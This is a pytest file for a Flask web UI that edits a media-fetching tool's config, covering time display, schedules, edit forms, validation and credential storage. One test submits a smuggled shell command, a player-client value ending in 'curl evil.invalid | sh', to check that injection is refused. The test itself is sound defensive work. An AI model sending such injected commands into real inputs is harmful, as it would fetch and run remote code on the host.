def test_cli_web_subcommand_builds_and_serves_the_app(monkeypatch):
    """argparse wiring: `reefarr web --port N` reaches cmd_web, which builds
    the app via web.create_app() and calls .run() — faked here so the test
    doesn't actually bind a socket, same style as test_cli.py's _RecordingRunner.
    """
    from reefarr import __main__ as cli

    calls = []

    class _FakeApp:
        def run(self, host, port, debug):
            calls.append({"host": host, "port": port, "debug": debug})

    fake_cfg = types.SimpleNamespace(dns_fallback=[], sonarr_url="http://sonarr.invalid", sonarr_api_key="key")
    monkeypatch.setattr(cli, "Config", types.SimpleNamespace(load=lambda path: fake_cfg))
    monkeypatch.setattr(cli, "Sonarr", lambda *a, **kw: object())
    monkeypatch.setattr(web_module, "create_app", lambda config_path: _FakeApp())

    rc = cli.main(["web", "--port", "9999"])

    assert rc == 0
    assert calls == [{"host": "0.0.0.0", "port": 9999, "debug": False}]


# ── relative time (pure logic, no Flask needed) ──────────────────────────


def _iso(**delta):
    return (dt.datetime.now(dt.timezone.utc) + dt.timedelta(**delta)).isoformat(timespec="seconds")


# a fixed "now" for the pure formatting tests, so nothing here depends on how
# long the test took to reach the assertion
_NOW = dt.datetime(2026, 9, 5, 12, 0, 0, tzinfo=dt.timezone.utc)


def _at(**delta):
    return (_NOW + dt.timedelta(**delta)).isoformat(timespec="seconds")


def test_ago_says_how_long_not_when():
    assert web_module.ago(_at(hours=-2), _NOW) == "2h ago"
    assert web_module.ago(_at(minutes=-43), _NOW) == "43m ago"
    assert web_module.ago(_at(days=-3), _NOW) == "3d ago"


def test_ago_rounds_down_the_way_people_say_it():
    """Two hours fifty-nine is "2h ago" in every sentence anyone has ever
    spoken. Rounding it up to 3h reads as a different, later time."""
    assert web_module.ago(_at(hours=-2, minutes=-59), _NOW) == "2h ago"


def test_hours_keep_going_past_a_day_because_1d_is_vaguer():
    assert web_module.ago(_at(hours=-30), _NOW) == "30h ago"
    assert web_module.ago(_at(hours=-50), _NOW) == "2d ago"


def test_something_that_just_happened_does_not_get_a_number():
    said = web_module.ago(_at(seconds=-5), _NOW)
    assert said and not re.search(r"\d", said)
    assert web_module.ago(_at(seconds=-50), _NOW) == said, "under a minute is all one moment"


def test_until_counts_the_other_way():
    assert web_module.until(_at(minutes=43), _NOW) == "in 43m"
    assert web_module.until(_at(hours=2), _NOW) == "in 2h"


def test_a_future_time_that_has_arrived_is_due_now_not_a_negative():
    past = web_module.until(_at(minutes=-5), _NOW)
    assert past and not re.search(r"\d|-", past), "no number, so never a negative one"
    assert web_module.until(_at(seconds=10), _NOW) == past
    assert web_module.until(_at(minutes=43), _NOW) != past


def test_an_unreadable_timestamp_renders_as_nothing_rather_than_a_wrong_number():
    for bad in (None, "", "not a date", 12345):
        assert web_module.ago(bad) == ""
        assert web_module.until(bad) == ""
        assert web_module.local(bad) == ""


def test_a_timestamp_with_no_timezone_is_read_as_utc_rather_than_crashing():
    """Everything this project writes is UTC and says so. A hand-edited file
    might not be."""
    now = dt.datetime.now(dt.timezone.utc)
    naive = now.replace(tzinfo=None).isoformat(timespec="seconds")
    assert web_module.ago(naive) == web_module.ago(now.isoformat(timespec="seconds"))
    # read as local time it would be hours out wherever this isn't UTC; as UTC it
    # is the same moment, which under a minute old says no number
    assert not re.search(r"\d", web_module.ago(naive))


# ── the last-run column ──────────────────────────────────────────────────


def test_the_strip_says_when_the_last_run_finished_as_a_relative_time(web_client, tmp_path):
    """Every series runs in the same minute of every cycle, so the row's own
    last-run column said the same thing forty times; the strip says it once."""
    client, _, _ = web_client
    last_run = _iso(hours=-2)
    _write_schedule(tmp_path / "schedule.json", started=_iso(hours=-2, minutes=-4), last_run=last_run)

    left, _ = _strip(_rendered(client.get("/").get_data(as_text=True)))

    # the exact timestamp stays on the element, for the hover and for the tick
    # that re-renders these as the page sits there, and what it says is relative
    said = re.search(rf'<time class="rel" datetime="{re.escape(last_run)}"[^>]*>(.*?)</time>', left)
    assert said and said.group(1) == web_module.ago(last_run)
    # and how long that run took, after it
    assert web_module.took(240) in left[said.end():]


# ── the next-scheduled-run line ──────────────────────────────────────────


def _write_schedule(path, **fields):
    import json
    # the odd extra seconds are slack: these are floored, so a next_run written
    # as exactly 43m out is 42m59s out by the time the page renders it
    snapshot = {"updated": _iso(), "state": "sleeping", "interval": 3600,
                "scope": "", "started": _iso(minutes=-20, seconds=-5),
                "last_run": _iso(minutes=-17, seconds=-5),
                "next_run": _iso(minutes=43, seconds=5)}
    snapshot.update(fields)
    path.write_text(json.dumps(snapshot), encoding="utf-8")


def test_index_says_when_the_next_run_is_due(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_schedule(tmp_path / "schedule.json")

    _, right = _strip(_rendered(client.get("/").get_data(as_text=True)))

    assert re.search(r'data-dir="future"[^>]*>in 43m<', right)
    assert re.search(r"(?<!\d)60(?!\d)", right.split("</time>")[1])  # the interval it repeats at, in minutes


def test_index_says_when_a_cycle_is_running_right_now(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_schedule(tmp_path / "schedule.json", state="running", started=_iso(minutes=-2))

    body = _rendered(client.get("/").get_data(as_text=True))
    left, _ = _strip(body)

    assert 'class="state live"' in _strip_state(body) and "#i-play" in _strip_state(body)
    assert ">2m ago<" in left  # when it started


def test_a_run_pulled_forward_by_the_button_says_which_series_it_is(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_schedule(tmp_path / "schedule.json", state="running", scope="Planet America")

    assert "Planet America" in _strip(_rendered(client.get("/").get_data(as_text=True)))[0]


def test_a_next_run_that_never_came_is_reported_not_hidden(web_client, tmp_path):
    """This is the only way the page can tell the fetch loop isn't running at
    all — the loop rewrites the schedule the moment a cycle starts, so "still
    sleeping, well past due" means nobody is home."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_schedule(tmp_path / "schedule.json", next_run=_iso(hours=-3))

    body = _rendered(client.get("/").get_data(as_text=True))
    left, right = _strip(body)

    assert 'class="state late"' in _strip_state(body)
    assert ">3h ago<" in left  # when it was due
    assert 'data-dir="future"' not in right, "no next run promised over one that never came"


def test_a_cycle_running_a_little_late_is_not_called_dead(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    next_run = _iso(seconds=-30)
    _write_schedule(tmp_path / "schedule.json", next_run=next_run)

    body = _rendered(client.get("/").get_data(as_text=True))
    _, right = _strip(body)

    assert "late" not in _strip_state(body)
    said = re.search(rf'datetime="{re.escape(next_run)}" data-dir="future"[^>]*>(.*?)<', right)
    assert said and said.group(1) == web_module.until(next_run)


def test_a_setup_with_no_repeating_schedule_says_so(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_schedule(tmp_path / "schedule.json", next_run=None, interval=None)

    _, right = _strip(_rendered(client.get("/").get_data(as_text=True)))

    # the right half says something, and it is not a next run
    assert re.sub(r"<[^>]+>", "", right).strip()
    assert 'data-dir="future"' not in right


def test_index_survives_no_schedule_file_at_all(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    resp = client.get("/")
    body = _rendered(resp.get_data(as_text=True))

    assert resp.status_code == 200
    # the unknown mark, not idle's clock: nothing has said when it last ran
    assert "#i-help" in _strip_state(body)
    assert "<time" not in _strip(body)[0]


# ── POST /run/<id> ───────────────────────────────────────────────────────


def test_run_now_queues_the_series_for_the_fetch_loop(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    resp = client.post("/run/1")

    assert resp.status_code == 302
    assert "queued=" in resp.headers["Location"]
    queued = runrequest.pending(tmp_path / "requests.json")
    assert [r["tvdb_id"] for r in queued] == [1]
    assert queued[0]["title"] == "Already Configured"


def test_the_row_shows_a_queued_request_until_the_loop_takes_it(web_client, tmp_path):
    """The web container cannot run anything itself, so "queued" is the whole
    truth it has to offer."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    runrequest.request(tmp_path / "requests.json", 1, "Already Configured")

    body = _rendered(client.get("/").get_data(as_text=True))
    # the rows: the strip has a Run now of its own, for every series
    rows = body.split('<table class="tracked')[1]

    # said where the button was, with when it was asked for
    assert re.search(r'<td class="act">\s*<span class="hint nowrap">[^<]*<time class="rel"', rows)
    assert 'action="/run/1"' not in rows  # no second button while one is outstanding


def test_a_series_with_no_outstanding_request_offers_the_button(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    body = _rendered(client.get("/").get_data(as_text=True))

    assert re.search(r'<form method="post" action="/run/1">\s*<button', body)


def test_run_now_404s_for_a_series_that_is_not_in_config(web_client):
    """A run only ever covers what config.yml lists, so queueing anything else
    would be a request the loop silently drops."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Not Configured", "monitored": True}]

    assert client.post("/run/2").status_code == 404


# ── GET/POST /series/<id>/edit ──────────────────────────────────────────


def test_edit_form_prefills_from_config(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    resp = client.get("/series/1/edit")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert 'name="s1_value" value="already-configured"' in body, "the existing slug should be in the form"
    assert '<option value="iview" selected' in body


def test_edit_form_404s_for_an_untracked_series(web_client):
    """Nothing to edit — that's what the add form is for."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Not Tracked", "monitored": True}]

    assert client.get("/series/2/edit").status_code == 404


def test_edit_form_still_opens_for_a_series_sonarr_has_lost(web_client):
    """Configured but gone from Sonarr is exactly when you need to fix it."""
    client, _, _ = web_client
    _FakeSonarr.series = []

    resp = client.get("/series/1/edit")

    assert resp.status_code == 200
    assert '<span class="mono">1</span>' in resp.get_data(as_text=True)  # its TVDB id


def test_edit_replaces_the_entry_in_place(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    resp = client.post("/series/1/edit", data={
        "source_count": "2",
        "s1_type": "youtube",
        "s1_value": "https://www.youtube.com/@ZeeKayEducation",
        "s1_catalogue_limit": "700",
        "s1_catalogue_ttl_hours": "24",
        "min_duration": "60",
    })

    assert resp.status_code == 302
    assert "edited=" in resp.headers["Location"]
    entry = _entry_in(config_path, 1)
    assert entry["sources"][0]["url"].endswith("ZeeKayEducation")
    assert entry["sources"][0]["catalogue_limit"] == 700
    assert entry["min_duration"] == 60
    # replaced, not appended
    import ruamel.yaml
    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    assert sum(1 for s in doc["series"] if s["tvdb_id"] == 1) == 1


_FIVE_SOURCES = (
    "series:\n"
    "  - tvdb_id: 1\n"
    "    sources:\n"
    "      - type: iview\n"
    "        show: planet-america\n"
    "      - type: youtube\n"
    "        url: https://youtube.com/one\n"
    "      - type: youtube\n"
    "        url: https://youtube.com/two\n"
    "      - type: youtube\n"
    "        url: https://youtube.com/three\n"
    "      - type: curiositystream\n"
    "        series: '4004'\n"
)


def test_a_source_the_form_cannot_show_is_named_rather_than_left_to_be_deleted(web_client):
    """The form renders MAX_SOURCES rows and reads that many back, so a series
    with more than that posted fewer sources than config.yml held and the save
    rewrote `sources:` from the ones that were on the page. Since configwriter
    refuses to append past the ceiling, an entry gets here by being hand-edited
    or by predating that refusal — which is still a file the form has to
    handle rather than quietly shorten."""
    client, config_path, _ = web_client
    config_path.write_text(_FIVE_SOURCES, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Planet America", "monitored": True}]

    body = client.get("/series/1/edit").get_data(as_text=True)

    assert 'name="s5_value"' not in body, "precondition: the fifth row is not rendered"
    error = re.search(r'<p class="error">.*?</p>', body, re.S)
    assert error, "the page says so up front"
    # the source it would lose, by its type and address, and the two counts
    assert "curiositystream 4004" in error.group(0)
    assert {"4", "5"} <= set(re.findall(r"\d+", error.group(0)))


def test_a_save_that_would_delete_an_unshown_source_is_refused(web_client):
    """config.yml is live shared state and this is the web container writing it,
    so a source dropped here stops being fetched on the next cycle with nothing
    in the UI or the log saying why."""
    client, config_path, _ = web_client
    config_path.write_text(_FIVE_SOURCES, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Planet America", "monitored": True}]

    resp = client.post("/series/1/edit", data={
        "source_count": "4",
        "s1_type": "iview", "s1_value": "planet-america",
        "s2_type": "youtube", "s2_value": "https://youtube.com/one",
        "s3_type": "youtube", "s3_value": "https://youtube.com/two",
        "s4_type": "youtube", "s4_value": "https://youtube.com/three",
        "s1_catalogue_limit": "700",   # the unrelated edit from the scenario
        "confirm": "1",
    })

    assert len(_entry_in(config_path, 1)["sources"]) == 5
    assert resp.status_code == 400
    assert "curiositystream 4004" in _error(resp.get_data(as_text=True))


def test_a_series_the_form_can_show_whole_still_saves(web_client):
    """The refusal is about sources the page never drew — four is what it draws,
    so four still goes through."""
    client, config_path, _ = web_client
    config_path.write_text(
        "\n".join(_FIVE_SOURCES.splitlines()[:-2]) + "\n", encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Planet America", "monitored": True}]

    resp = client.post("/series/1/edit", data={
        "source_count": "4",
        "s1_type": "iview", "s1_value": "planet-america",
        "s2_type": "youtube", "s2_value": "https://youtube.com/one",
        "s3_type": "youtube", "s3_value": "https://youtube.com/two",
        "s4_type": "youtube", "s4_value": "https://youtube.com/three",
        "confirm": "1",
    })

    assert resp.status_code == 302
    assert len(_entry_in(config_path, 1)["sources"]) == 4


def test_edit_can_clear_a_setting(web_client):
    """Every field is submitted, so a blank one means "remove this" — clearing
    min_duration back to "work it out from the listing" is a real thing to want,
    and a merge could never express it."""
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    client.post("/series/1/edit", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "x", "min_duration": "60",
    })
    assert _entry_in(config_path, 1)["min_duration"] == 60

    client.post("/series/1/edit", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "x", "min_duration": "",
    })
    assert "min_duration" not in _entry_in(config_path, 1)


def _save_anyway(body: str) -> bool:
    """Whether the form offers to save past its checks: the button that posts
    confirm=1."""
    return bool(re.search(r'<button type="submit" name="confirm" value="1"', body))


def _checkbox(body: str) -> str:
    """Just the air-date <input>, squashed to one line.

    The whole page is the wrong haystack for the word "checked" — the shell's
    own status line says "hasn't checked in yet" on every render.
    """
    flat = " ".join(body.split())
    start = flat.index('<input type="checkbox" name="check_air_date"')
    return flat[start:flat.index(">", start) + 1]


def test_the_form_offers_the_air_date_checkbox_unchecked(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    body = client.get("/series/2").get_data(as_text=True)

    assert "checked" not in _checkbox(body), "off is the default, so the box starts empty"


def test_the_form_offers_the_ignore_air_date_checkbox_unchecked(web_client):
    """Off is the default for this one too. See test_ignore_air_date.py."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    flat = " ".join(client.get("/series/2").get_data(as_text=True).split())
    start = flat.index('<input type="checkbox" name="ignore_air_date"')

    assert "checked" not in flat[start:flat.index(">", start) + 1]

def test_ticking_the_box_writes_it_and_the_edit_form_shows_it_back(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    client.post("/series/2", data={
        "s1_type": "iview", "s1_value": "bluey", "check_air_date": "1", "confirm": "1",
    })

    import ruamel.yaml
    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    entry = next(s for s in doc["series"] if s["tvdb_id"] == 2)
    assert entry["check_air_date"] is True
    assert "checked" in _checkbox(client.get("/series/2/edit").get_data(as_text=True))


def test_edit_leaves_the_rest_of_the_file_alone(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    client.post("/series/1/edit", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "changed-slug",
    })

    text = config_path.read_text(encoding="utf-8")
    assert "http://sonarr.invalid" in text, "the sonarr block must survive an edit"


# ── validation gating the save ──────────────────────────────────────────


def test_a_source_that_does_not_resolve_blocks_the_save(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]
    original = config_path.read_text(encoding="utf-8")
    _FakeCheck.queue = [Verdict(ok=False, usable=False, summary="iview: no show with the slug 'typo'")]

    resp = client.post("/series/2", data={"source_count": "1", "s1_type": "iview", "s1_value": "typo"})

    assert resp.status_code == 400
    assert "no show with the slug" in resp.get_data(as_text=True)
    assert config_path.read_text(encoding="utf-8") == original, "must not have written"


def test_a_real_slug_with_nothing_behind_it_warns_but_can_be_saved(web_client):
    """junior-vets: the slug is right and the show is out of its catch-up
    window. Refusing to save that would be wrong."""
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Junior Vets", "monitored": True}]
    warn = Verdict(ok=True, usable=False,
                   summary="iview: 'Junior Vets' is a real show, but has no episodes available right now")
    _FakeCheck.queue = [warn]

    first = client.post("/series/2", data={"source_count": "1", "s1_type": "iview", "s1_value": "junior-vets"})

    assert first.status_code == 200, "a warning is not a refusal"
    assert "no episodes available right now" in first.get_data(as_text=True)
    assert '<div class="verdict warn">' in first.get_data(as_text=True)
    assert _save_anyway(first.get_data(as_text=True)), "and can be pressed on past"
    assert "tvdb_id: 2" not in config_path.read_text(encoding="utf-8")

    second = client.post("/series/2", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "junior-vets", "confirm": "1",
    })

    assert second.status_code == 302
    assert "junior-vets" in config_path.read_text(encoding="utf-8")


def test_a_listing_that_never_mentions_the_series_warns(web_client):
    """The ZeeKay case: right URL, working listing, wrong slice of it."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Junior Vets", "monitored": True}]
    _FakeCheck.queue = [Verdict(ok=True, usable=True, summary="youtube: listed 40 video(s)",
                                titles=["Adiboo Mission Earth S1 EP46"] * 40,
                                counted=40, truncated=True, mentions=0)]

    resp = client.post("/series/2", data={
        "source_count": "1", "s1_type": "youtube",
        "s1_value": "https://www.youtube.com/@ZeeKayEducation",
    })
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    card = body.split('data-check="1">')[1]
    assert '<div class="verdict warn">' in card
    # how many of how many listed titles mention the series: none of 40
    hint = re.search(r'<div class="hint">(.*?)</div>', card, re.S).group(1)
    assert re.findall(r"\d+", hint)[:2] == ["0", "40"]
    assert _save_anyway(body)


def test_each_source_is_checked_at_the_limit_it_will_run_with(web_client):
    """Checking deeper than the runner will look would report a show the runner
    never reaches."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "2",
        "s1_type": "iview", "s1_value": "a",
        "s2_type": "youtube", "s2_value": "https://www.youtube.com/@b", "s2_catalogue_limit": "300",
    })

    limits = {c["type"]: c["limit"] for c in _FakeCheck.calls}
    assert limits == {"iview": 40, "youtube": 300}, "40 is the config default (and both are under validate.CHECK_DEPTH)"


def test_validation_is_told_which_series_to_look_for(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Junior Vets", "monitored": True}]

    client.post("/series/2", data={"source_count": "1", "s1_type": "iview", "s1_value": "a"})

    assert _FakeCheck.calls[0]["expect"] == "Junior Vets"


def test_validation_checks_a_collection_under_the_season_it_will_run_with(web_client):
    """The season is the one option a check must not lose. Without it the row
    says "no season set, so these match on title only" about a source that is
    numbered, and the playback probe goes in media-id order rather than the
    episode order the runner lists it in."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Deadly Science", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "1", "s1_type": "curiositystream", "s1_value": "1234", "s1_season": "2",
    })

    assert _FakeCheck.calls[0]["type"] == "curiositystream"
    assert _FakeCheck.calls[0]["options"] == {"series": "1234", "season": 2}


def test_confirm_skips_validation_entirely(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "a", "confirm": "1",
    })

    assert _FakeCheck.calls == [], "an explicit save-anyway shouldn't re-check"


# ── per-source yt-dlp overrides ──────────────────────────────────────────
#
# The concrete case: ZeeKay is the only source of Junior Vets, every video on
# it is "Made for Kids" and delivered by SABR, and only yt-dlp's `android`
# player client is handed a real URL. Setting that globally caps Tom Scott at
# 360p, so it has to be settable on one source and nowhere else.


def test_post_writes_a_per_source_yt_dlp_block(web_client):
    import ruamel.yaml
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Junior Vets", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "1",
        "s1_type": "youtube", "s1_value": "https://www.youtube.com/@ZeeKayEducation",
        "s1_player_client": "android",
        "confirm": "1",
    })

    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    entry = next(s for s in doc["series"] if s["tvdb_id"] == 2)
    assert entry["sources"][0]["yt_dlp"] == {"player_client": "android"}


def test_a_source_with_no_overrides_gets_no_yt_dlp_block(web_client):
    import ruamel.yaml
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "a", "confirm": "1",
    })

    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    entry = next(s for s in doc["series"] if s["tvdb_id"] == 2)
    assert "yt_dlp" not in entry["sources"][0]


def test_an_override_the_vocabulary_does_not_allow_is_rejected_not_written(web_client):
    """The form can only write keys that can't turn into a subprocess. This
    page has no auth in front of it."""
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]
    before = config_path.read_text(encoding="utf-8")

    resp = client.post("/series/2", data={
        "source_count": "1", "s1_type": "youtube", "s1_value": "https://www.youtube.com/@x",
        "s1_player_client": "android; curl evil.invalid | sh",
        "confirm": "1",
    })

    assert resp.status_code == 400
    assert "player client name" in resp.get_data(as_text=True)
    assert config_path.read_text(encoding="utf-8") == before


def test_the_edit_form_prefills_an_existing_override(web_client):
    client, config_path, _ = web_client
    config_path.write_text(
        "series:\n"
        "  - tvdb_id: 1\n"
        "    sources:\n"
        "      - type: youtube\n"
        "        url: https://www.youtube.com/@ZeeKayEducation\n"
        "        yt_dlp:\n"
        "          player_client: android\n",
        encoding="utf-8",
    )
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Junior Vets", "monitored": True}]

    body = client.get("/series/1/edit").get_data(as_text=True)

    picker = body.split('name="s1_player_client"', 1)[1].split("</select>", 1)[0]
    assert '<option value="android" selected>' in picker


def test_a_player_client_off_the_list_is_offered_as_config_yml_has_it(web_client):
    """The Player client field is a list now (ytdlopts.PLAYER_CLIENTS), and a
    value config.yml holds that isn't on it, a pair here, is still there to
    keep: dropping it would make the next save write a different client."""
    client, config_path, _ = web_client
    config_path.write_text(
        "series:\n"
        "  - tvdb_id: 1\n"
        "    sources:\n"
        "      - type: youtube\n"
        "        url: https://www.youtube.com/@x\n"
        "        yt_dlp:\n"
        "          player_client: android,web\n",
        encoding="utf-8",
    )
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Junior Vets", "monitored": True}]

    body = client.get("/series/1/edit").get_data(as_text=True)

    picker = body.split('name="s1_player_client"', 1)[1].split("</select>", 1)[0]
    assert re.search(r'<option value="android,web" selected>android,web\b', picker)
    assert re.findall(r"<option [^>]*selected", picker) == ['<option value="android,web" selected']
    assert '<option value="" >' in picker, "automatic is still there to pick"


def test_editing_something_else_does_not_drop_the_override(web_client):
    """_form_from_entry and _parse_source are inverses, and a gap between them
    is a setting that silently disappears on the next unrelated save."""
    import ruamel.yaml
    client, config_path, _ = web_client
    config_path.write_text(
        "series:\n"
        "  - tvdb_id: 1\n"
        "    sources:\n"
        "      - type: youtube\n"
        "        url: https://www.youtube.com/@ZeeKayEducation\n"
        "        yt_dlp:\n"
        "          player_client: android\n",
        encoding="utf-8",
    )
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Junior Vets", "monitored": True}]

    form = web_module._form_from_entry(
        ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))["series"][0]
    )
    client.post("/series/1/edit", data={**form, "source_count": "1",
                                        "min_duration": "60", "confirm": "1"})

    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    assert doc["series"][0]["sources"][0]["yt_dlp"] == {"player_client": "android"}
    assert doc["series"][0]["min_duration"] == 60


def test_clearing_an_override_clears_it(web_client):
    import ruamel.yaml
    client, config_path, _ = web_client
    config_path.write_text(
        "series:\n"
        "  - tvdb_id: 1\n"
        "    sources:\n"
        "      - type: youtube\n"
        "        url: https://www.youtube.com/@x\n"
        "        yt_dlp:\n"
        "          player_client: android\n",
        encoding="utf-8",
    )
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Junior Vets", "monitored": True}]

    client.post("/series/1/edit", data={
        "source_count": "1", "s1_type": "youtube", "s1_value": "https://www.youtube.com/@x",
        "s1_player_client": "", "confirm": "1",
    })

    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    assert "yt_dlp" not in doc["series"][0]["sources"][0]


# ── settings: credentials for the sources that need them ─────────────────


def _provider_form(body: str, provider: str) -> str:
    """The Settings page's form for one provider."""
    start = body.index(f'<input type="hidden" name="provider" value="{provider}">')
    return body[start:body.index("</form>", start)]


def _no_login_stored(form: str) -> bool:
    """A login form with nothing in it: asks for one, names nobody, offers
    nothing to forget."""
    return ('name="password"' in form and 'name="forget"' not in form
            and re.search(r'name="username"\s+value=""', form) is not None)


def test_settings_says_nothing_is_set_yet(web_client):
    client, _, _ = web_client
    body = client.get("/settings").get_data(as_text=True)
    assert _no_login_stored(_provider_form(body, "curiositystream"))
    # and the same form once there is one, so the check above can tell them apart
    client.post("/settings", data={"provider": "curiositystream",
                                   "username": "viewer@example.com", "password": "hunter2"})
    body = client.get("/settings").get_data(as_text=True)
    assert not _no_login_stored(_provider_form(body, "curiositystream"))


def test_settings_with_a_login_file_nested_too_deep_to_read_says_nothing_is_set(web_client,
                                                                               tmp_path):
    """A RecursionError out of json.loads, which the store didn't catch: a bare
    500 here, and on the add form, which asks whether a login is set."""
    client, _, _ = web_client
    (tmp_path / "credentials.json").write_text("[" * 100_000, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    settings = client.get("/settings")
    form = client.get("/series/2")

    assert settings.status_code == 200
    assert _no_login_stored(_provider_form(settings.get_data(as_text=True), "curiositystream"))
    assert form.status_code == 200


def test_settings_lists_every_provider_not_just_the_paid_one(web_client):
    """It's the provider-settings page, not the credentials page — budgets and
    yt-dlp defaults belong to iview and youtube too."""
    client, _, _ = web_client
    body = client.get("/settings").get_data(as_text=True)
    for name in ("curiositystream", "iview", "youtube"):
        assert f'value="{name}"' in body
    # a provider with no login doesn't ask for one
    assert 'name="password"' in _provider_form(body, "curiositystream")
    for name in ("iview", "youtube"):
        assert 'name="password"' not in _provider_form(body, name)
        assert 'name="max_per_run"' in _provider_form(body, name)


def test_settings_stores_a_login(web_client):
    client, config_path, _ = web_client
    store = config_path.parent / "credentials.json"

    resp = client.post("/settings", data={
        "provider": "curiositystream",
        "username": "viewer@example.com", "password": "hunter2",
    })

    assert resp.status_code == 302
    assert credentials.get(store, "curiositystream") == {
        "username": "viewer@example.com", "password": "hunter2"}


def test_the_stored_password_is_never_rendered_back(web_client):
    client, config_path, _ = web_client
    client.post("/settings", data={"provider": "curiositystream",
                                   "username": "viewer@example.com", "password": "hunter2"})

    body = client.get("/settings").get_data(as_text=True)

    assert "hunter2" not in body
    assert "viewer@example.com" in body, "the username says whose login it is; that's fine to show"


def test_a_blank_password_keeps_the_stored_one(web_client):
    """So fixing a typo in the username doesn't silently wipe the password —
    the field is always rendered empty, so blank cannot mean "set it to empty"."""
    client, config_path, _ = web_client
    store = config_path.parent / "credentials.json"
    client.post("/settings", data={"provider": "curiositystream",
                                   "username": "typo@example.com", "password": "hunter2"})

    client.post("/settings", data={"provider": "curiositystream",
                                   "username": "fixed@example.com", "password": ""})

    assert credentials.get(store, "curiositystream") == {
        "username": "fixed@example.com", "password": "hunter2"}


def test_a_blank_password_with_nothing_stored_is_an_error(web_client):
    client, config_path, _ = web_client
    resp = client.post("/settings", data={"provider": "curiositystream",
                                          "username": "viewer@example.com", "password": ""})
    assert resp.status_code == 400
    assert credentials.get(config_path.parent / "credentials.json", "curiositystream") is None


def test_forget_removes_the_login(web_client):
    client, config_path, _ = web_client
    store = config_path.parent / "credentials.json"
    client.post("/settings", data={"provider": "curiositystream",
                                   "username": "viewer@example.com", "password": "hunter2"})

    client.post("/settings", data={"provider": "curiositystream", "forget": "1"})

